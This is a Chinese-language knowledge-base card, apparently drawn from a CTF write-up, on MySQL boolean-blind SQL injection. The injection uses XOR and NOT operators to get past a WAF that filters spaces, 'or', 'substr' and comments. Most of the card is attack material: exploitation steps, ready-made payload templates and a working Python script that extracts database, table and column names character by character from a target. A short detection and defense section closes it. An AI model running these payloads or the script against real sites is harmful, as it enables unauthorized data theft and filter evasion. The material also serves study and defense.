---
id: web-generic-sqli-xor-not-boolean-blind-paren-space-no-comment
title: 异或（^）+取反（!）构造布尔盲注：or/and/substr/空格/# 被过滤时用 ^'1'='1 无注释收尾、括号代空格、ASCII(MID(...)) 逐字符爆破
type: scenario
domain: web
path: web/generic/sqli
technique: xor-not-boolean-blind-paren-space-no-comment
tags:
- sqli
- mysql
- blind
- boolean
- xor
- waf-bypass
- keyword-filter
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1312
  verified_at: '2026-12-15T22:14:01+08:00'
  notes: '已对照原文第1节与4张截图核对：过滤空格、+、*、or、substr 且 # 注释不可用；^ 为 MySQL 位异或（截图 SELECT ''1''^''1''=0、SELECT ''1''^''0''=1）；id=1''^''1 错误、id=1''^''0 正常；模板 id=2''^!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(schema_name))FROM(information_schema.schemata)),pos,1))=ord))^''1''=''1，脚本以页面含 Tip 判真假；FROM(/WHERE( 括号代空格、MID 代 substr、^''1''=''1 无注释收尾、GROUP_CONCAT 枚举，脚本与原文字符集一致（原文库名中的赛事名已按作者处理替换为中性库名 appdb）。未验证点：未复跑脚本；原标题含 or/and，原文第1节仅明确列出过滤 空格、+、*、or、substr（''等一些字符''），正文触发条件未列 and，属轻微泛化。原文未给受影响版本区间，不设 affected_versions；无 CVE；无 sources 字段。'
url: /docs/web/generic/sqli/web-generic-sqli-xor-not-boolean-blind-paren-space-no-comment/
draft: false
kb_aliases:
- 异或盲注
- XOR 布尔盲注
- 括号代替空格布尔盲注
- ^! 构造布尔条件
- MID 替代 substr 盲注
- 无注释闭合 ^'1'='1
---

## 一句话结论

当 `空格、+、*、or、substr` 被过滤且 `#` 注释不可用时，MySQL 的位异或 `^` 可以顶替 `and/or` 把条件拼进原比较表达式：`id=2'^!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(schema_name))FROM(information_schema.schemata)),1,1))=104))^'1'='1`——页面出现固定正常文案（原文 `Tip`）即条件成立。`!()` 取反、`^` 串联、括号分隔关键字代替空格（`FROM(`/`WHERE(`）、`MID` 顶替 `substr`、结尾用 `^'1'='1` 而非注释符把引号闭合；脚本逐字符爆破即可拖库取表拿列 。

## 原理

- **`^` 是 MySQL 的位异或运算符**，字符串操作数先转整数：原文实测 `SELECT '1'^'1'` 得 0、`SELECT '1'^'0'` 得 1。原查询形如 `id='$id'`，输入 `id=1'^'1` 使 SQL 变成 `id=('1'^'1')` 即 `id=0`（无此行 → 错误页），输入 `id=1'^'0` 变成 `id=1`（有行 → 正常页）——先确认布尔 oracle 与 `^` 可用。
- **条件构造**：把判断写成 `!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(schema_name))FROM(information_schema.schemata)),pos,1))=ord))`，子查询返回 1/0，`!` 取反，再与 `'2'`、`'1'` 异或并 `='1'` 收尾。原文脚本固定前缀 `?id=2'^`，把 `!(...)` 与 `^'1'='1` 拼在后面；条件真假对应 SQL 最终命中的行是否存在，进而决定响应是否含 `Tip`。
- **无空格**：SQL 词法只需 token 边界，不必是空格字符——`FROM(`、`WHERE(`、`SELECT(...)` 用括号把关键字与后续表达式隔开即可；函数调用本身也不需要空格。
- **无 `substr`**：`MID(str,pos,1)` 是 MySQL 中与 `SUBSTR` 同义的函数；`ASCII(...)` 取单字符码点，脚本按可打印字符集逐个比 `ASCII(...)=ord(c)`，命中即锁定该位字符。
- **无 `#`/`--` 注释**：payload 不依赖注释——末尾 `^'1'='1` 正好把原 SQL 末尾待闭合的单引号吃进一个合法的比较链里（`'1'='1'`），因此注释符被禁也能构造完整语句。
- **聚合枚举**：`GROUP_CONCAT(schema_name)`（默认逗号分隔）一次取全部库名，再依次把子查询换成 `information_schema.tables WHERE(table_schema='...')`、`information_schema.columns WHERE(table_name='...')`、目标 `库.表` 的列，逐位爆破；脚本字符集含 `_` 与 `,` 以覆盖库表列名。
- **为什么成立**：布尔盲注只需要一位真/假信号；WAF 删掉的是 `or/and/substr/空格/#` 这些具体字符串，而 MySQL 里 `^`、`!`、括号、`MID`、`ASCII`、`GROUP_CONCAT` 都能表达等价语义，黑名单无法覆盖全部等价语法。

## 触发条件

- MySQL/MariaDB 后端，字符串上下文可注入且单引号未被转义（`id='$id'`）。
- WAF/黑名单过滤了 `空格`、`+`、`*`、`or`、`substr`，且 `#`/`--` 注释不可用（但 `^`、`!`、括号、`MID`、`ASCII`、`GROUP_CONCAT`、`information_schema`、`=`、单引号均未拦）。
- 页面存在可区分的真/假响应（错误页 vs 正常页/固定文案，如原文的 `Tip`），无需回显数据、无需时间延迟。

## 利用步骤

1. 探测：提交 `id=1'^'1`（错误）与 `id=1'^'0`（正常），确认 `^` 可用且响应以行是否存在分真假；同时确认空格/or/substr/# 被过滤。
2. 套用条件模板 `id=2'^!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(<表达式>))FROM(<表>)),{pos},1))={ord}))^'1'='1`，`pos` 从 1 递增、`ord` 遍历字符集，响应含 `Tip` 即命中，把该字符拼进结果进入下一位。
3. 依次更换子查询：库（`information_schema.schemata`）→表（`information_schema.tables WHERE(table_schema='库')`）→列（`information_schema.columns WHERE(table_name='表')`）→数据（`库.表`）。注意 `WHERE(`/`FROM(` 紧贴写、`MID` 代 `substr`。
4. 每个字符串从 `pos=1` 扫到无命中为止。
5. 用 `requests` 循环跑脚本（原文即如此），最后拿库表列数据。

## PoC

```python
import requests

dic = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_,"
url = "http://TARGET/?id=2'^"
keyword = "Tip"
string = ""

for i in range(1, 300):
    for j in dic:
        payload = ("!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(schema_name))"
                   "FROM(information_schema.schemata)),{0},1))={1}))^'1'='1").format(i, ord(j))
        r = requests.get(url + payload)
        if keyword in r.text:
            string += j
            break
print(string)   # 原文结果: information_schema,appdb,mysql,performance_schema
```

```sql
-- 单行手测模板（无空格、无注释）：
id=2'^!(SELECT(ASCII(MID((SELECT(GROUP_CONCAT(schema_name))FROM(information_schema.schemata)),1,1))=104))^'1'='1
```

原文用同一模板依次得到库 `information_schema,appdb,mysql,performance_schema`、表 `do_y0u_l1ke_long_t4ble_name,news`、列 `d0_you_als0_l1ke_very_long_column_name`，最后读出 flag。

## 变体与关联

- 关联：[[web-generic-sqli-xor-boolean-oracle-no-equal-sign]]（`=` 被过滤时用 `^` 顶替等号做 BENCHMARK 时间盲注；本卡是 `or/and` 被过滤时用 `^` 组条件做回显布尔盲注，触发条件与 oracle 不同）。
- 关联：[[web-generic-sqli-mysql-false-injection-implicit-cast-constant-true]]（其“盲注变体”一句同样给出 `'^!(...)= '1'` 形式的异或布尔盲注；本卡补充完整的无空格/无 substr/无注释模板与逐字符脚本）。
- 关联：[[web-generic-sqli-keyword-double-write-bypass]]（关键字被替换为空时的双写绕过）、[[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]（括号代空格 + MID 免逗号）。
- 变体：`&&`/`||`/`xor` 未被拦时可替代 `^`；`+`/`-`/`*`/`/` 在布尔上下文也能组合条件。
- 变体：无回显时把 `^` 与 `sleep()/benchmark()` 组合，或换 `HAVING`/`CASE` 结构造时间 oracle。

## 检测与防御

- 源码层：使用预处理语句/参数化查询，禁止把用户输入拼进 SQL 字符串；不要依赖关键字黑名单。
- 防御：转义/禁止单引号（引号内的注入被转义后此链不成立）；统一错误页与状态码，削弱“行存在与否”的响应差异；对参数值做类型与长度校验，对高频枚举请求限速。
- 检测：请求中出现 `^` 与 `!(` 组合、`FROM(`/`WHERE(` 等无空格写法、`MID(`+`ASCII(`+`GROUP_CONCAT`+`information_schema` 同现、同一参数短时间大量不同 payload（字符集遍历）都是自动化盲注特征。
